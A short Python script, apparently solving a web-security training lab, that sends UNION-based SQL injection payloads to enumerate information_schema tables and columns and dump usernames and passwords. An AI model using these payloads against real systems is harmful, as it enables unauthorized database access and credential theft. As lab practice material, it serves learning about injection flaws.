"""
Queries for getting tables, columns, and details from information_schema in SQL injection attacks.
get tables: SELECT table_name from information_schema.tables
get columns: SELECT column_name from information_schema.columns where table_name='users'
get details: SELECT username, password from users
"""

import requests

session = requests.session()
base_url = 'https://0a9c00e5034883a1815bde8500af007e.web-security-academy.net/'
tables_payload = "' UNION SELECT table_name, null FROM information_schema.tables -- "
columns_payload = "' UNION SELECT column_name, null FROM information_schema.columns WHERE table_name='users_ziubxw' -- "
payload = "' UNION SELECT username_rapzhy, password_olcdqx FROM users_ziubxw -- "

response = session.get(base_url + 'filter?category=' + payload)
print(response.text)